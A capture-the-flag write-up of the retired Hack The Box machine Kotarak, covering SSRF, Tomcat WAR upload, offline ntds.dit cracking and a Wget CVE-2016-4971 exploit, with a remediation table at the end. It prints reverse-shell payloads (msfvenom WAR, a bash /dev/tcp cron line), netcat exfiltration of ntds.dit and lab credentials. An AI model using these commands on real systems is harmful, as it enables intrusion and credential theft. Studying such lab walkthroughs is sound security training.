# Hack The Box — Kotarak

**Platform:** Hack The Box
**Difficulty:** Hard
**OS:** Linux
**Target IP:** 10.10.10.55
**Skills:** Server-Side Request Forgery (SSRF) for internal port scanning and local service access, Tomcat Manager credential leakage via SSRF-read config file, malicious WAR-file deployment, offline `ntds.dit`/SYSTEM-hive hash extraction (`secretsdump.py`), NTLM hash cracking, `authbind` for binding privileged ports as a non-root user, GNU Wget < 1.18 HTTP→FTP redirect arbitrary file write (CVE-2016-4971)
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Kotarak is built almost entirely around a single SSRF vulnerability in a "secure browsing" proxy service, used repeatedly for different purposes at each stage: first to port-scan the host's own loopback interface, then to read a leaked Tomcat configuration file that yields admin credentials, giving a straightforward WAR-upload foothold. From there, leftover artifacts from an old Windows penetration test (`ntds.dit` + a SYSTEM registry hive) are recovered and cracked offline to pivot to a second Linux user. Root is reached inside a separate LXC container the box hosts, exploited through a long-deprecated GNU Wget vulnerability that lets an HTTP server redirect Wget into fetching from a malicious FTP server and writing its response to an arbitrary file path — abused here to drop a root-run cron job.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 8009 | Apache JServ Protocol (AJP) — Tomcat's binary connector |
| 8080 | Apache Tomcat |
| 60000 | Apache httpd (custom PHP application) |

Tomcat's Manager page (`/manager/html`) requires authentication and default credentials don't work; directory brute-forcing against both Tomcat ports turns up nothing further. Port 60000 hosts a custom PHP application calling itself a "private browsing" service — a form that takes a URL and fetches it server-side, immediately worth treating as a likely SSRF candidate given what the feature's entire purpose is.

### Web enumeration (port 60000)
Brute-forcing this host finds `index.php`, `url.php` (the fetch form itself), `info.php` (a `phpinfo()` page, noted for its `file_uploads = on` setting but not needed for this particular path), and `server-status`. Submitting the form with an attacker-controlled URL pointed at a local Python HTTP server confirms the server genuinely performs the fetch itself (SSRF), returning the resulting page content/listing rather than just rendering a client-side redirect. Trying a `file://` scheme against `/etc/passwd` is explicitly blocked (`"try harder"`), ruling out the most direct local-file-read path but not SSRF itself.

## Initial Access

**Technique 1: SSRF-driven internal port scan, then config-file disclosure via SSRF → Tomcat Manager WAR upload**

Since the fetch form happily retrieves arbitrary URLs server-side, it can be pointed at the host's own loopback interface to reach services that are bound only to `127.0.0.1` and therefore invisible from outside — a classic SSRF-to-internal-network-access escalation. Confirming the mechanism against a known-open port:
```bash
curl "http://10.10.10.55:60000/url.php?path=http://127.0.0.1:22"
```
returns an expected SSH-banner-mismatch error, while an unused port returns nothing — giving a reliable true/false oracle. Automating this across the full port range:
```bash
wfuzz -c -z range,1-65535 --hl=2 "http://10.10.10.55:60000/url.php?path=http://localhost:FUZZ"
```
surfaces several internally-bound-only ports, including **888**, which responds with a directory listing — among its contents, a **`backup`** entry. Reading that backup directory's files through the same SSRF form shows it contains a copy of Tomcat's own `tomcat-users.xml` — the configuration file that defines Tomcat Manager accounts and their passwords:
```
creds : admin : 3@g01PdhB!
```
This credential works directly against the Tomcat Manager login on port 8080, which — exactly as on other Tomcat-based HTB boxes — accepts a WAR (Web Application Archive) upload as a normal administrative feature, giving code execution as soon as a crafted archive is deployed and requested:
```bash
msfvenom -p java/shell_reverse_tcp LHOST=10.10.14.54 LPORT=9001 -f war -o rev.war
```
Uploading and deploying `rev.war` through the Manager UI, then requesting its path (`/rev`) with a listener running:
```bash
nc -nlvp 9001
```
returns a shell as the `tomcat` system account.

**Technique 2: Recovering and cracking a leftover Active Directory database (`ntds.dit` + SYSTEM hive) found on disk**

`tomcat`'s home directory contains two files that are unmistakably **artifacts from an unrelated, earlier Windows penetration-testing engagement** rather than anything native to this Linux host: a file named in the pattern of a captured `ntds.dit` (Active Directory's database file, which stores every domain account's password hash) and a corresponding Windows `SYSTEM` registry hive (needed to decrypt the database's encryption key). Both are exfiltrated over a raw `netcat` transfer:
```bash
nc -lnvp 443 > ntds.dit
```
```bash
cat ntds.dit | nc 10.10.14.15 443
```
(repeated for the SYSTEM hive). With both files locally, Impacket's `secretsdump.py` parses and decrypts the database entirely offline — exactly the way a real post-exploitation AD-compromise would be processed:
```bash
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL | tee addump
```
This dumps NTLM hashes for every domain account, including machine accounts (`$`-suffixed, effectively uncrackable by design and not worth attempting) and `krbtgt` (also not realistically crackable and not useful here). Of the remaining human accounts, submitting the hashes to an online cracking service successfully recovers a plaintext password for `atanas`:
```
creds : atanas : Password123!
```
`atanas`'s account has no SSH login shell configured, but since a shell is already held as `tomcat`, a straightforward `su atanas` with the recovered password lands a session as that user directly.

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: GNU Wget < 1.18 HTTP→FTP redirect arbitrary file write (CVE-2016-4971), abused inside an LXC container to plant a root cron job**

As `atanas`, two files are visible at the root of the filesystem: a decoy `flag.txt` (explicitly a red herring — not the real root flag) and `app.log`, which reads like an Apache-style access log but actually records repeated **`wget`** requests originating from `10.0.3.133` — a separate address range distinct from the box's own, implying a **separate container or VM** (which turns out to be an LXC container the host also runs) is periodically trying to fetch `archive.tar.gz` from this host every two minutes. The log also discloses the exact **Wget client version in use: 1.16**.

Wget versions prior to 1.18 contain a well-documented vulnerability (CVE-2016-4971): when a plain HTTP request is answered with a redirect pointing to an **FTP** URL, Wget's FTP-handling code fails to properly sanitize the server-supplied filename, allowing a malicious FTP server to dictate **where on the local filesystem** the fetched content gets written — turning what should be a simple download into an arbitrary file write, with content fully controlled by the attacker-run FTP server.

Since the requesting host (`10.0.3.133`) is asking this box (acting as the HTTP server in this exchange) for a file, this is attacker-favorable: a server can be stood up here that responds with exactly the crafted redirect needed to drive the victim's Wget client into writing anywhere on its own filesystem. Because port 80 is a privileged port and the current shell is unprivileged, **`authbind`** — a utility that lets a non-root process bind to restricted low-numbered ports by using a pre-authorized configuration rather than requiring root — is used to stand up both the HTTP listener and the FTP server as the unprivileged `atanas` user:
```bash
authbind nc -nlvp 80
```
confirms the two-minute request cycle is real and currently active. The published exploit-db PoC for this CVE is adapted with the correct network parameters:
```python
HTTP_LISTEN_IP = '10.0.3.1'
HTTP_LISTEN_PORT = 80
FTP_HOST = '10.10.10.55'
FTP_PORT = 21

ROOT_CRON = "* * * * * root bash -c 'bash -i >& /dev/tcp/10.10.14.54/9002 0>&1' \n"
```
The payload targets `/etc/cron.d/` — a directory where any file dropped in the correct crontab format is automatically picked up and executed **as root** by cron inside that container, meaning the arbitrary-file-write primitive is turned directly into arbitrary root command execution without needing any further escalation step:
```bash
authbind python -m pyftpdlib -p21 -w
```
```bash
authbind python wget_exploit.py
```
```bash
nc -nlvp 9002
```
Within the next couple of minutes, the container's scheduled Wget request arrives, gets redirected into fetching from the malicious FTP server, writes the crafted cron file into `/etc/cron.d/`, and cron executes it — returning a reverse shell running as root inside the container.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| SSRF in the "private browsing" fetch form | User-supplied URLs were fetched server-side with no restriction on destination host/port | Validate and allow-list permitted destination hosts/schemes for any server-side fetch feature; block requests to loopback/internal address ranges explicitly |
| Tomcat credentials disclosed via an internally-reachable backup file | `tomcat-users.xml` backup was readable from a service only meant to be reachable via loopback, which the SSRF bypassed | Never store configuration backups containing credentials in any web-reachable path, even one nominally restricted to localhost; SSRF defeats that assumption entirely |
| Tomcat Manager WAR-upload RCE | Authenticated Manager access is, by design, equivalent to code execution via WAR deployment | Restrict Manager access to trusted management networks only; treat any exposed Manager credential as a direct path to full compromise |
| Leftover sensitive artifacts (`ntds.dit` + SYSTEM hive) left on an unrelated host | Pentest/engagement artifacts from an entirely different assessment were left accessible on this box | Never leave sensitive engagement data (AD database dumps, credential material) on systems after an assessment concludes; treat such artifacts as highly sensitive and purge them promptly |
| Wget < 1.18 HTTP→FTP redirect arbitrary file write (CVE-2016-4971) | Outdated Wget client blindly trusted a server-redirected FTP filename when deciding where to write downloaded content | Upgrade Wget to ≥ 1.18 (or current); never allow an internal automation job to fetch content from a host it does not fully trust |
| Root cron job triggerable via an arbitrary-file-write primitive | `/etc/cron.d/` accepted any correctly-formatted file dropped into it with no additional validation of its origin | This is standard, intended cron behavior — the real fix is preventing the file-write primitive upstream (patch Wget); defense-in-depth could also restrict what processes/users can ever cause files to land in cron-watched directories |

## Tools Used
- Nmap
- wfuzz (SSRF-driven internal port scan)
- curl
- msfvenom
- Netcat
- Impacket `secretsdump.py`
- Online NTLM hash-cracking service
- `authbind`
- Python (`pyftpdlib`, adapted exploit-db PoC for CVE-2016-4971)
